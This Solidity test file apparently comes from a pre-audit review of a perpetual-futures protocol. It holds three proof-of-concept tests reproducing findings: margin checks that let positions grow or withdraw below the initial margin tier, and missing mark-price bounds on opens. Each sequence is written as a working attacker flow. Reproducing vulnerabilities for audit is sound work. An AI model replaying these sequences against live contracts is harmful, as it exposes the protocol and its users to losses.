// SPDX-License-Identifier: GPL-3.0-or-later
pragma solidity 0.8.30;

import {Base} from "../../../test/Base.sol";
import {Perp} from "../../../src/Perp.sol";
import {USDC, MIN_OPENING_MARGIN, Q96} from "../../../src/libraries/Constants.sol";
import {SafeTransferLib} from "@solady/src/utils/SafeTransferLib.sol";
import "../../../src/libraries/Structs.sol";
import {PoolId} from "@uniswap/v4-core/src/types/PoolId.sol";
import {IBeacon} from "@strobe/beacons/src/interfaces/IBeacon.sol";
import {BalanceDelta} from "@uniswap/v4-core/src/types/BalanceDelta.sol";

/// @title Repro_Positions
/// @notice Minimal PoCs for the "positions" execution region at the pre-audit baseline.
///         Each test is written to PASS iff the corresponding vulnerability is present at this commit.
///
/// @dev Shared facts used by every test below (see src/libraries/PerpLogic.sol + test/mocks):
///      - takerMarginRatios() = (init 10%, liq 5%, backstop 2%)  -> 1e6 == 100%.
///      - The pool is initialized at the Beacon index (~50 * Q96), so 1e6 perp costs ~50e6 USDC.
///      - Every action in a single block leaves the EMAs frozen at their constructor value
///        (index, ammPrice) = (INITIAL_INDEX, INITIAL_INDEX), because calcEmas() with dt == 0 is a no-op.
///        With those frozen EMAs the mock Pricing.fairPrice() collapses to avg(spotAmmPrice, spotIndex),
///        i.e. the mark price the contract checks health against is exactly (ammPrice + index) / 2.
///        This lets each test recompute the *exact* health ratio PerpLogic used, with no oracle guessing.
contract Repro_Positions is Base {
    Perp internal perp;
    IBeacon internal beacon;

    uint256 internal constant INIT_MR = 0.1e6; // taker initial margin ratio (10%)
    uint256 internal constant LIQ_MR = 0.05e6; // taker liquidation margin ratio (5%)

    function setUp() public override {
        super.setUp();
        (beacon, perp,) = deployBeaconAndPerp();
    }

    /// @dev Recomputes the taker health ratio (scaled by 1e6) exactly as PerpLogic.isHealthy() does,
    ///      valuing the position at mark = (ammPrice + `index`) / 2 (the frozen-EMA fair price).
    function _takerHealthBps(uint256 posId, uint256 index) internal view returns (uint256) {
        Position memory pos = perp.positions(posId);
        (,, uint256 ammPrice,) = perp.poolState();
        uint256 mark = (ammPrice + index) / 2;

        int256 a0 = int256(pos.delta.amount0());
        int256 a1 = int256(pos.delta.amount1());
        int256 perpVal = a0 * int256(mark) / int256(Q96);
        uint256 posVal = perpVal >= 0 ? uint256(perpVal) : uint256(-perpVal);
        int256 equity = int256(uint256(pos.margin)) + perpVal + a1;

        if (equity <= 0) return 0;
        return uint256(equity) * 1e6 / (posVal + 1);
    }

    /// @dev Opens a very deep, wide maker so the taker below can ratchet exposure to several perps while
    ///      the AMM price stays inside the +/-10% price-impact band. Margin is set far above the maker's
    ///      value so the 100% maker-init requirement is trivially satisfied.
    function _openDeepMaker() internal {
        address maker = makeAddr("deepMaker");
        openMaker(perp, maker, maker, 100_000e6, 1.5e9, int24(36870), int24(40950));
    }

    /* ---------------------------------------------------------------------------------------------- */
    /* rd3-C-01: Exposure increases bypass the initial margin requirement                             */
    /* ---------------------------------------------------------------------------------------------- */

    /// rd3-C-01 — Exposure increases bypass the initial margin requirement
    ///
    /// openTaker gates new exposure at the initial margin ratio (10%), but adjustTaker's post-action
    /// health check (PerpLogic.adjustTaker, the `pos.liqMarginRatio` branch) is measured against the
    /// *liquidation* ratio (5%) regardless of whether the adjustment increased |perpDelta|. A holder can
    /// therefore open a small, initial-margin-compliant long and then ratchet exposure up with
    /// marginDelta == 0, landing the position between the maintenance and initial tiers without posting
    /// any incremental init-tier collateral — exactly the state openTaker would have rejected.
    ///
    /// Mechanism: adjustTaker validates increased exposure against liqMarginRatio instead of the initial
    /// margin ratio, so an exposure increase can leave health below init (10%) but above liq (5%).
    /// Assertion (bug present): after the marginDelta == 0 exposure increase, the position exists with the
    /// enlarged size AND its recomputed health sits in [liq, init) — below the init tier openTaker enforces.
    function test_rd3_C_01_exposure_increase_bypasses_initial_margin() public {
        _openDeepMaker();

        address attacker = makeAddr("c01_attacker");
        // Open a small, clearly init-compliant long: 1.0 perp (~50 notional) backed by 15 USDC (~30%).
        uint256 posId = openTaker(perp, attacker, attacker, 15e6, int256(1.0e6));

        int128 sizeBefore = perp.positions(posId).delta.amount0();
        assertEq(sizeBefore, int128(1.0e6), "opened 1.0 perp long");
        // Sanity: at open the position is comfortably above the initial margin tier.
        assertGe(_takerHealthBps(posId, INITIAL_INDEX), INIT_MR, "opened above init margin");

        // Ratchet exposure up by +2.5 perp posting ZERO additional margin.
        vm.prank(attacker);
        perp.adjustTaker(
            AdjustTakerParams({posId: posId, marginDelta: 0, perpDelta: int256(2.5e6), amt1Limit: MAX_AMT1_IN})
        );

        // The exposure increase went through (openTaker would have demanded 2x the collateral).
        assertEq(perp.positions(posId).delta.amount0(), int128(3.5e6), "exposure ratcheted to 3.5 perp");

        // The resulting health bypassed the initial tier: below 10% (init) yet above 5% (liq).
        uint256 health = _takerHealthBps(posId, INITIAL_INDEX);
        assertLt(health, INIT_MR, "init margin requirement bypassed (health < 10%)");
        assertGe(health, LIQ_MR, "still above liquidation tier (adjust did not revert)");
    }

    /* ---------------------------------------------------------------------------------------------- */
    /* rd1-H-06: adjustTaker Allows Expo Below Init Margin                                             */
    /* ---------------------------------------------------------------------------------------------- */

    /// rd1-H-06 — adjustTaker Allows Expo Below Init Margin
    ///
    /// openTaker enforces the taker initial margin ratio, but adjustTaker checks post-adjust health only
    /// against the stored liquidation ratio (PerpLogic.adjustTaker). A holder can open at the initial
    /// margin and then *withdraw* margin (marginDelta < 0, perpDelta == 0) down toward the liquidation
    /// tier, obtaining more leverage than openTaker would ever allow. The only lower guard on a withdrawal
    /// is `netMargin >= MIN_OPENING_MARGIN`, which does not enforce the initial *ratio* on a larger
    /// position.
    ///
    /// Mechanism: adjustTaker validates a margin withdrawal against liqMarginRatio (5%), so a holder can
    /// pull collateral until health is below the initial tier (10%) but still above liquidation (5%).
    /// Assertion (bug present): after the withdrawal the holder received the withdrawn USDC AND the
    /// position's recomputed health sits in [liq, init) — leverage the initial-margin gate forbids.
    function test_rd1_H_06_adjustTaker_withdraw_below_init_margin() public {
        _openDeepMaker();

        address attacker = makeAddr("h06_attacker");
        // Open a 2.0 perp long (~100 notional) with 30 USDC of margin (~30%, well above init).
        uint256 posId = openTaker(perp, attacker, attacker, 30e6, int256(2.0e6));
        assertGe(_takerHealthBps(posId, INITIAL_INDEX), INIT_MR, "opened above init margin");

        uint256 marginBefore = perp.positions(posId).margin;
        uint256 balBefore = ERC20balance(attacker);

        // Withdraw 22 USDC of margin (perpDelta == 0). netMargin stays above MIN_OPENING_MARGIN (~5e6),
        // so the only gate is adjustTaker's liq-ratio health check.
        vm.prank(attacker);
        perp.adjustTaker(AdjustTakerParams({posId: posId, marginDelta: -22e6, perpDelta: 0, amt1Limit: 0}));

        // The withdrawal paid out to the holder and reduced stored margin.
        assertEq(ERC20balance(attacker) - balBefore, 22e6, "holder received withdrawn margin");
        assertLt(perp.positions(posId).margin, marginBefore, "margin reduced");

        // Post-withdrawal leverage exceeds the initial-margin ceiling: below 10% (init), above 5% (liq).
        uint256 health = _takerHealthBps(posId, INITIAL_INDEX);
        assertLt(health, INIT_MR, "leverage exceeds initial margin ceiling (health < 10%)");
        assertGe(health, LIQ_MR, "still above liquidation tier (adjust did not revert)");
    }

    /* ---------------------------------------------------------------------------------------------- */
    /* rd3-H-01: Position Actions Lack Mark-Price Bounds                                               */
    /* ---------------------------------------------------------------------------------------------- */

    /// rd3-H-01 — Position Actions Lack Mark-Price Bounds
    ///
    /// User parameters (OpenTakerParams / AdjustTakerParams) only constrain the AMM leg (amt1Limit) and
    /// carry no acceptable Beacon/mark-price range or deadline. The Beacon-derived mark price sets a
    /// position's value and health, yet a caller cannot bound it. A Beacon update landing between the
    /// user's intent and execution therefore silently changes the risk of the opened position while every
    /// AMM slippage limit is still satisfied — the position simply opens against the new mark.
    ///
    /// Here the Beacon index drops hard (mocked to 10 * Q96) just before an openTaker long executes,
    /// simulating an oracle update front-running the transaction. Because the mark = (ammPrice + index)/2,
    /// the very same fill is worth far less and opens with a far thinner margin buffer than the caller
    /// would have gotten at the pre-update index — and no parameter existed to reject it.
    ///
    /// Mechanism: no position action accepts a mark/Beacon bound, so execution-time Beacon movement is
    /// unbounded and reshapes the opened position's health with only AMM slippage satisfied.
    /// Assertion (bug present): the long still opens at the requested size after the Beacon move, and its
    /// health at the moved index is less than half its health at the pre-update index.
    function test_rd3_H_01_open_lacks_mark_price_bound() public {
        openMaker(perp);

        // Simulate a large downward Beacon update landing right before the user's action executes.
        uint256 movedIndex = 10 * Q96;
        vm.mockCall(address(beacon), abi.encodeWithSelector(IBeacon.index.selector), abi.encode(movedIndex));

        // The only user-supplied protection (amt1Limit, an AMM slippage cap) cannot express a mark bound.
        address user = makeAddr("h01_user");
        uint256 posId = openTaker(perp, user, user, 10e6, int256(0.4e6));

        // The action executed despite the substantial Beacon move (there was no bound to stop it).
        assertEq(perp.positions(posId).delta.amount0(), int128(0.4e6), "opened at requested size post-move");

        // Same fill, valued at the two indices: the unbounded oracle move more than halved the buffer.
        uint256 healthMoved = _takerHealthBps(posId, movedIndex);
        uint256 healthExpected = _takerHealthBps(posId, INITIAL_INDEX);
        assertGt(healthExpected, 0, "sanity: healthy at pre-update index");
        assertLt(healthMoved * 2, healthExpected, "unbounded mark move more than halved position health");
    }

    /// @dev Small helper to read a USDC balance without pulling extra imports into call sites.
    function ERC20balance(address who) internal view returns (uint256) {
        return usdc.balanceOf(who);
    }
}
